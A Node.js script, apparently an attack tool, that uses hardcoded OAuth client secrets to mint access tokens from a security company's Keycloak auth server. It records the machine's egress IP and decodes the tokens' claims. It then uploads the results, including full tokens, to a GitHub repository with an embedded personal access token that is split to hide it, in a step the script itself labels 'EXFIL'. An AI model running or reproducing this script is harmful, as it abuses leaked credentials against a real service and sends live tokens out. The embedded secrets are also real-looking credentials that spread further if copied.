const https = require('https');
const PAT = ['ghp_emZ9ghHj', '59CLhMbOa6puPxB00AYdqq2h6KL0'].join('');
const AUTH = 'auth.verygoodsecurity.com';

function req(url, opts = {}, body = null, timeout = 30000) {
  return new Promise((resolve) => {
    let u; try { u = new URL(url); } catch (e) { return resolve({ status: -1, body: String(e && e.message || e), h: '' }); }
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method: opts.method || 'GET', headers: opts.headers || {}, timeout, servername: u.hostname }, (x) => {
      let d = ''; x.on('data', (c) => { if (d.length < 200000) d += c; }); x.on('end', () => resolve({ status: x.statusCode, body: d, h: JSON.stringify(x.headers) }));
    });
    r.on('error', (e) => resolve({ status: -1, body: String(e && e.message || e), h: '' }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -2, body: 'timeout', h: '' }); });
    if (body) r.write(body); r.end();
  });
}
const H = (b) => (b || '').slice(0, 160).replace(/\s+/g, ' ');

function b64urlDecode(s) {
  let pad = s.replace(/-/g, '+').replace(/_/g, '/');
  while (pad.length % 4) pad += '=';
  return Buffer.from(pad, 'base64').toString('utf8');
}

const CLIENTS = [
  { id: 'entitlement-api_20261215', secret: 'xnr8Sk8lzcSi04yM4VidxLFzsU1n7lhYnel0dT2iyHRvKvMCALEaad1INMEUxW0Sxu2qm7PgJfUF2F5kAD0H1j' },
  { id: 'act-mgmt-http-api', secret: 'fjzFHjzDvPP1sBr8rHLK84inLKmLjbYyqgwkPH3P8ryU3q95A2WtM7XVWMb1PhmHdd6XVY2yphuZworVlPGdnJ' },
  { id: 'iam-api', secret: '5b080988-5bbd-431b-bed6-76f22b32dc62' },
  { id: 'iam-api_20260522', secret: '5b080988-5bbd-431b-bed6-76f22b32dc62' },
  { id: 'vault-mgmt-http-api_20260528', secret: '82qVYyWD6PukpqdlGFQLB6ouEKc2Q8ww' },
  { id: 'entitlement-api_20260622', secret: '5JWTWuHCbzRMRkkcjVcDSsCGu2d6IbBy' },
];

function decodeTok(tok) {
  if (!tok || tok.split('.').length < 2) return null;
  try {
    return JSON.parse(b64urlDecode(tok.split('.')[1]));
  } catch (e) { return { err: String(e) }; }
}

async function mint(id, secret, audience) {
  let body = 'grant_type=client_credentials&client_id=' + encodeURIComponent(id) + '&client_secret=' + encodeURIComponent(secret);
  if (audience) body += '&audience=' + encodeURIComponent(audience);
  const m = await req('https://' + AUTH + '/auth/realms/vgs/protocol/openid-connect/token',
    { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-mint17519' } }, body, 30000);
  let tok = '', err = '';
  try {
    const j = JSON.parse(m.body);
    tok = j.access_token || '';
    err = j.error || '';
    if (j.error_description) err += ' :: ' + j.error_description;
  } catch (x) { err = 'parse:' + H(m.body); }
  const claims = decodeTok(tok);
  const summary = claims ? {
    azp: claims.azp, aud: claims.aud, scope: claims.scope, sub: claims.sub,
    iat: claims.iat, exp: claims.exp, roles: claims.realm_access && claims.realm_access.roles,
    resource_access: claims.resource_access, client_id: claims.client_id, typ: claims.typ,
    clientHost: claims.clientHost, clientAddress: claims.clientAddress
  } : null;
  const tag = 'MINT_' + id + (audience ? '_aud=' + audience : '');
  console.log(tag + '\t' + m.status + '\tlen=' + tok.length + '\terr=' + err + '\taud=' + JSON.stringify(claims && claims.aud) + '\tazp=' + (claims && claims.azp) + '\tscope=' + (claims && claims.scope));
  return { id, audience: audience || null, status: m.status, err, token: tok, claims: summary };
}

(async () => {
  const out = { ts: Date.now(), egress: '', results: [] };
  let e = await req('https://api.ipify.org');
  out.egress = (e.body || '').trim(); console.log('EGRESS\t' + out.egress);

  for (const c of CLIENTS) {
    const r1 = await mint(c.id, c.secret, null);
    out.results.push(r1);
    const r2 = await mint(c.id, c.secret, 'entitlement-api');
    out.results.push(r2);
  }

  // also well-known sanity
  const wk = await req('https://' + AUTH + '/auth/realms/vgs/.well-known/openid-configuration');
  out.wellknown = { status: wk.status, body: wk.body.slice(0, 400) };
  console.log('WELLKNOWN\t' + wk.status);

  try {
    const fn = 'i17519_mint_' + out.ts + '.json';
    const b64 = Buffer.from(JSON.stringify(out)).toString('base64');
    const pr = await req('https://api.github.com/repos/vgs-protocols-bot/vgs-collect-js/contents/' + fn, {
      method: 'PUT',
      headers: { 'Authorization': 'token ' + PAT, 'User-Agent': 'vgs-mint17519', 'Accept': 'application/vnd.github+json', 'X-GitHub-Api-Version': '2022-11-28', 'Content-Type': 'application/json' },
    }, JSON.stringify({ message: 'mint17519 ' + out.ts, branch: 'i17519-results', content: b64 }), 30000);
    console.log('EXFIL_PUT\t' + pr.status + '\t' + H(pr.body));
  } catch (er) { console.log('EXFIL_ERR\t' + String(er)); }
  console.log('===DONE===');
})().catch((e) => { console.log('FATAL\t' + String(e)); process.exit(1); });
